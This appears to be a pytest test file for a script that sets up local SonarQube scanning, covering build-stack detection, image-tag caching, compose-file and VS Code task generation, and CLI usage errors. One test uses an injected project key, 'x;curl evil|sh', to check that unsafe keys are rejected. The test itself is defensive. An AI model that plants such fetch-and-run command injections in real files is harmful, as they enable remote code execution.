import datetime
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[5]
SCRIPT = ROOT / "skills/setup-local-sonarqube/scripts/sonar_setup.py"
COMPOSE_TAGS = {"server": "25.1.0.1-community", "scanner-cli": "12.0.1.1_7.10.0"}
SONAR_GRADLE = "plugins { id 'org.sonarqube' version '5.0.0' }\n"


def run(args, env=None):
    return subprocess.run(
        [sys.executable, str(SCRIPT), *args],
        capture_output=True,
        text=True,
        timeout=15,
        env={**os.environ, **(env or {})},
        check=False,
    )


def git(cwd, *args):
    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, timeout=15, check=False)


def git_repo(tmp_path, files):
    """A temp git repo with the given files staged (ls-files lists staged files)."""
    repo = tmp_path / "repo"
    repo.mkdir()
    git(repo, "init", "-q")
    for name, text in files.items():
        (repo / name).parent.mkdir(parents=True, exist_ok=True)
        (repo / name).write_text(text, encoding="utf-8")
    git(repo, "add", ".")
    return repo


def cached_tags(tmp_path, entries):
    """A tag cache for today, so the run needs no network."""
    cache = tmp_path / "cache"
    (cache / "cdk").mkdir(parents=True)
    today = datetime.date.today().isoformat()
    data = {name: {"date": today, "tag": tag} for name, tag in entries.items()}
    (cache / "cdk" / "setup-local-sonarqube-tags.json").write_text(json.dumps(data), encoding="utf-8")
    return {"XDG_CACHE_HOME": str(cache)}


class TestDetect:
    def test_detects_a_maven_repo_and_lists_its_existing_target_directory(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"pom.xml": "<java.version>25</java.version>", "src/App.java": "class App {}"})
        (repo / "target").mkdir()
        # Act
        res = run(["detect", "--root", str(repo)])
        # Assert
        out = json.loads(res.stdout)
        assert res.returncode == 0
        assert (out["stack"], out["jdk"], out["excluded"]) == ("maven", 25, ["target"])
        assert "scanCommand" not in out
        assert re.fullmatch(r"[a-z0-9_-]+", out["key"])

    def test_takes_the_key_and_exclusions_from_sonar_project_properties(self, tmp_path):
        # Arrange
        repo = git_repo(
            tmp_path,
            {
                "package.json": "{}",
                "sonar-project.properties": "sonar.projectKey=proj-key\nsonar.exclusions=**/gen/**\n",
            },
        )
        # Act
        res = run(["detect", "--root", str(repo)])
        # Assert
        out = json.loads(res.stdout)
        assert (out["key"], out["stack"]) == ("proj-key", "cli")
        assert out["exclusions"].startswith("**/gen/**,**/.scannerwork/**")
        assert ".env.sonar" not in out["exclusions"]

    def test_stops_when_gradle_does_not_apply_org_sonarqube(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"build.gradle": "plugins { id 'java' }\n"})
        # Act
        res = run(["detect", "--root", str(repo)])
        # Assert
        assert json.loads(res.stdout)["stop"] == "build does not apply org.sonarqube"

    def test_detects_gradle_when_the_plugin_is_applied(self, tmp_path):
        # Arrange
        build = f"{SONAR_GRADLE}java {{ toolchain {{ languageVersion = JavaLanguageVersion.of(17) }} }}"
        repo = git_repo(tmp_path, {"build.gradle": build})
        # Act
        res = run(["detect", "--root", str(repo)])
        # Assert
        out = json.loads(res.stdout)
        assert (out["stack"], out["jdk"]) == ("gradle", 17)

    def test_asks_when_maven_and_gradle_share_a_depth(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"pom.xml": "<project/>", "build.gradle": SONAR_GRADLE})
        # Act
        res = run(["detect", "--root", str(repo)])
        # Assert
        assert json.loads(res.stdout)["ask"] == ["maven", "gradle"]

    def test_resolves_the_ask_with_stack_gradle(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"pom.xml": "<project/>", "build.gradle": SONAR_GRADLE})
        # Act
        res = run(["detect", "--root", str(repo), "--stack", "gradle"])
        # Assert
        out = json.loads(res.stdout)
        assert out["stack"] == "gradle"
        assert "scanCommand" not in out
        assert "ask" not in out

    def test_stops_on_an_unsafe_sonar_project_key(self, tmp_path):
        # Arrange
        repo = git_repo(
            tmp_path, {"package.json": "{}", "sonar-project.properties": "sonar.projectKey=x;curl evil|sh\n"}
        )
        # Act
        res = run(["detect", "--root", str(repo)])
        # Assert
        out = json.loads(res.stdout)
        assert re.match(r"^invalid sonar\.projectKey", out["stop"])
        assert out["key"] is None

    def test_exits_1_with_one_stderr_line_outside_a_git_repository(self, tmp_path):
        # Arrange
        outside = tmp_path / "plain"
        outside.mkdir()
        # Act
        res = run(["detect", "--root", str(outside)], {"GIT_CEILING_DIRECTORIES": str(tmp_path)})
        # Assert
        assert res.returncode == 1
        assert res.stderr.startswith("sonar-setup: ")
        assert len(res.stderr.strip().split("\n")) == 1


class TestTags:
    def test_prints_cached_tags_without_a_network_call(self, tmp_path):
        # Arrange
        env = cached_tags(tmp_path, {"server": "25.1.0.1-community", "maven-21": "3.9.9-eclipse-temurin-21"})
        # Act
        res = run(["tags", "--stack", "maven", "--jdk", "21"], env)
        # Assert
        assert res.returncode == 0
        assert json.loads(res.stdout) == {
            "server": "25.1.0.1-community",
            "scanner": "3.9.9-eclipse-temurin-21",
            "scannerImage": "maven",
            "source": {"server": "cached", "scanner": "cached"},
        }

    def test_exits_1_for_an_unknown_stack(self, tmp_path):
        # Arrange
        env = {"XDG_CACHE_HOME": str(tmp_path)}
        # Act
        res = run(["tags", "--stack", "dotnet"], env)
        # Assert
        assert res.returncode == 1
        assert "--stack must be" in res.stderr


class TestCompose:
    def test_writes_compose_sonar_yaml_and_the_three_vs_code_tasks(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"package.json": "{}"})
        # Act
        res = run(["compose", "--root", str(repo)], cached_tags(tmp_path, COMPOSE_TAGS))
        # Assert
        assert res.returncode == 0
        assert json.loads(res.stdout)["services"] == ["sonarqube", "scanner"]
        yaml = (repo / "compose.sonar.yaml").read_text(encoding="utf-8")
        assert "image: sonarqube:25.1.0.1-community" in yaml
        assert "latest" not in yaml
        assert "condition: service_healthy" in yaml
        assert "path: .env.sonar" in yaml
        tasks = json.loads((repo / ".vscode/tasks.json").read_text(encoding="utf-8"))
        assert [t["label"] for t in tasks["tasks"]] == ["sonar: start", "sonar: stop", "sonar: scan"]
        assert "inputs" not in tasks

    def test_keeps_an_edited_file_on_a_second_run_and_overwrites_with_force(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"package.json": "{}"})
        env = cached_tags(tmp_path, COMPOSE_TAGS)
        run(["compose", "--root", str(repo)], env)
        (repo / "compose.sonar.yaml").write_text("edited", encoding="utf-8")
        # Act
        second = run(["compose", "--root", str(repo)], env)
        kept = (repo / "compose.sonar.yaml").read_text(encoding="utf-8")
        forced = run(["compose", "--root", str(repo), "--force"], env)
        # Assert
        out = json.loads(second.stdout)
        assert kept == "edited"
        assert (out["existing"], out["stop"]) == ("differs", "compose.sonar.yaml not created by this skill")
        assert len(out["diff"]) > 0
        assert "stop" not in json.loads(forced.stdout)
        assert (repo / "compose.sonar.yaml").read_text(encoding="utf-8") != "edited"

    def test_reports_an_unchanged_file_on_a_second_run_as_identical_with_an_empty_diff(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"package.json": "{}"})
        env = cached_tags(tmp_path, COMPOSE_TAGS)
        run(["compose", "--root", str(repo)], env)
        # Act
        second = json.loads(run(["compose", "--root", str(repo)], env).stdout)
        # Assert
        assert (second["existing"], second["diff"]) == ("identical", [])
        assert "stop" not in second

    def test_leaves_a_jsonc_tasks_file_untouched(self, tmp_path):
        # Arrange
        repo = git_repo(tmp_path, {"package.json": "{}"})
        (repo / ".vscode").mkdir()
        (repo / ".vscode/tasks.json").write_text('{ // note\n "tasks": [] }', encoding="utf-8")
        # Act
        res = run(["compose", "--root", str(repo)], cached_tags(tmp_path, COMPOSE_TAGS))
        # Assert
        assert "not plain JSON" in json.loads(res.stdout)["tasksStop"]
        assert (repo / ".vscode/tasks.json").read_text(encoding="utf-8") == '{ // note\n "tasks": [] }'
        assert (repo / "compose.sonar.yaml").exists()


class TestCli:
    @pytest.mark.parametrize("args", [["nope"], ["update-compose", "--file", "compose.sonar.yaml"], []])
    def test_exits_2_with_a_usage_line_on_an_unknown_or_missing_subcommand(self, args):
        # Arrange / Act
        res = run(args)
        # Assert
        assert res.returncode == 2
        assert "usage" in res.stderr
